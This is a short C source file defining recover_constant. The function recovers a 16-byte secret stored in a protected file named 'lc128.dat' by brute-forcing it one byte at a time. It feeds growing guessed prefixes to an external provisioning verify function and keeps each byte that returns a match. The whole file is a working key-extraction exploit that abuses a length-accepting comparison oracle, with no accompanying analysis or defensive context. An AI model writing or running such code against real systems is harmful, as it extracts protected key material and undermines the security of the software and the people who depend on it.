#include <stdint.h>

extern uint32_t DxProvisioning_VerifyBufferAgainsSfsFile(
    void *session, const char *filename,
    const void *expected, uint32_t length);

int recover_constant(void *session, uint8_t recovered[16], uint32_t match_status)
{
    for (uint32_t length = 1; length <= 16; ++length) {
        unsigned guess;
        for (guess = 0; guess < 256; ++guess) {
            recovered[length - 1] = (uint8_t)guess;
            if (DxProvisioning_VerifyBufferAgainsSfsFile(
                    session, "lc128.dat", recovered, length) == match_status)
                break;
        }
        if (guess == 256)
            return -1;
    }
    return 0;
}
